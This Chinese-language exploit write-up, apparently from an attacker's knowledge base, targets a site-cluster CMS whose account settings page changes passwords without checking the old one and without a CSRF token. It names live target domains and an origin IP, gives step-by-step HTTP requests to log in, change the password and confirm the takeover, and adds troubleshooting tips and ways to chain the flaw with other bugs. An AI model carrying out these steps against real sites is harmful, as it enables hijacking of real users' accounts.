# 站群 CMS 会员中心 /account/settings.php：改密不校验原密码 + 无 CSRF token → 持会话接管账号

> 目标实测：qiankunimage.com（源站 120.79.217.133），同一程序族的站群域（含本任务主目标 www.pc8833.com 一类）都按此判。
> 客户名/无关资产已去除；口令与 Cookie 值已脱敏。

## 1. 指纹与前置

指纹（全过即同一程序族）：
- `GET /account/login.php`、`GET /account/logined.php`、`GET /account/settings.php` 存在
- 登录页/landing 页内联 `var modulus="<hex>"` / `var exponent="10001"`（前端 RSA PKCS#1 v1.5 加密 email/password）
- 登录表单带 `safe_token`（40 位 hex），但账户设置页的改密表单**不带**
- 认证 Cookie 名形如 `77c4_ru`，值 = base64(`<uid>@<32hex 口令派生哈希>`)（后缀随实际口令变化，可当口令变更的判据）

前置：
1. 任意可自助注册的会员账号（无需特权）
2. 该账号的认证 Cookie（走正常登录拿）
3. 直连源站：`curl --noproxy '*' --resolve <domain>:443:<IP>`；python `requests` 用 `trust_env=False`

## 2. 复现步骤

### 2.1 取 safe_token 与 RSA 公钥
```http
GET /account/logined.php HTTP/1.1
Host: <HOST>
User-Agent: <UA>
```
→ 200（约 18KB），页面中：
- `name='safe_token' value='<40hex>'`
- `var modulus="<模数 hex>"` / `var exponent="10001"`

### 2.2 正常登录，取得认证 Cookie
```http
POST /account/login.php HTTP/1.1
Host: <HOST>
Content-Type: application/x-www-form-urlencoded

email=<RSA_K(<账号>)>&password=<RSA_K(<口令>)>&f_getpass=&auto_login=1&safe_token=<40hex>
```
→ `200 OK` + `Set-Cookie: <COOKIE_NAME>=<base64(uid@hash)>; path=/; secure`

### 2.3 确认改密表单无任何令牌
```http
GET /account/settings.php HTTP/1.1
Host: <HOST>
Cookie: <COOKIE_NAME>=<base64(uid@hash)>
```
→ 200（约 48KB），页面回显 `用户名 : <自己>`，表单：
```html
<form action="/account/settings.php" method="post" enctype="multipart/form-data">
  <!-- oldpassword / password / password2 / email / username / mobile ... -->
</form>
```
**搜不到 `safe_token` 或任何 hidden token**（与登录表单形成反差）。

### 2.4 用错误原密码提交改密
```http
POST /account/settings.php HTTP/1.1
Host: <HOST>
Cookie: <COOKIE_NAME>=<base64(uid@hash)>
Content-Type: application/x-www-form-urlencoded

email=<邮箱>&username=<用户名>&oldpassword=WRONG-OLD-PASS&password=<新口令>&password2=<新口令>&gender=1&mobile=13800138000&qq=&realname=&address=&zipcode=&avatar=&oavatar=&commit=提交
```
→ `HTTP/1.1 302 Found`（body 0B）→ 改密被受理

> 注：表单写的是 `enctype="multipart/form-data"`，实测 `application/x-www-form-urlencoded` 也被接受；两者都试一遍更稳。

### 2.5 判据：登录对照（**不要只看 302**）
| 请求 | 期望（漏洞成立） |
|---|---|
| 登录 + 原口令 | `302 / 0B`，**无 Set-Cookie**（旧口令已失效） |
| 登录 + 新口令 | `200` + `Set-Cookie <COOKIE_NAME>=base64(uid@<新哈希>)`（哈希与改密前不同） |

### 2.6 负面对照（区分「不校验原密码」与「只信 uid」）
- 不带 Cookie 访问/提交 `/account/settings.php` → `302 / 0B`
- 把 Cookie 里的 uid 篡改成 `1`/`admin`，但保留自己的口令哈希 → `302`
  ⇒ 服务端确实校验了会话/uid，缺陷是**会话内不校验 oldpassword**。

## 3. 影响
- **账号接管原语**：任何拿到目标认证 Cookie 的路径（本机 Cookie 窃取、同源 XSS、日志/Referer 泄露、共享设备）都可直接把口令改成攻击者的，后续长期登录。
- **CSRF 改密**：表单无 CSRF token，若浏览器对该 Cookie 不做 SameSite 限制（或用户用旧版浏览器/被诱导为 SameSite=None），跨站表单即可改密。
- 与同族其他缺陷组合：`/ajax/login_ajax.php?action=loginsms` 手机号枚举（kb id=863）+ 后台 `/admin/login.php` secode 明文（kb id=842）可先定位/注册账号，再用本条接管。

## 4. 失败常见原因排查
1. 走了系统代理 → 代理页返回假 200/假 302：`--noproxy '*'`、`requests(trust_env=False)`
2. 没先取 `safe_token` 或没做 RSA 加密 → 登录失败被误判成「账号不存在」
3. 多 A 记录目标挑了坏节点（全 502/超时）→ `--resolve` 换一个能返 200 的 IP
4. 用 multipart 提交而服务端只读 urlencoded（或反之）→ 两种都试
5. 改密成功后旧会话仍在：验证一定要**重新登录**，不要用原 Cookie 判断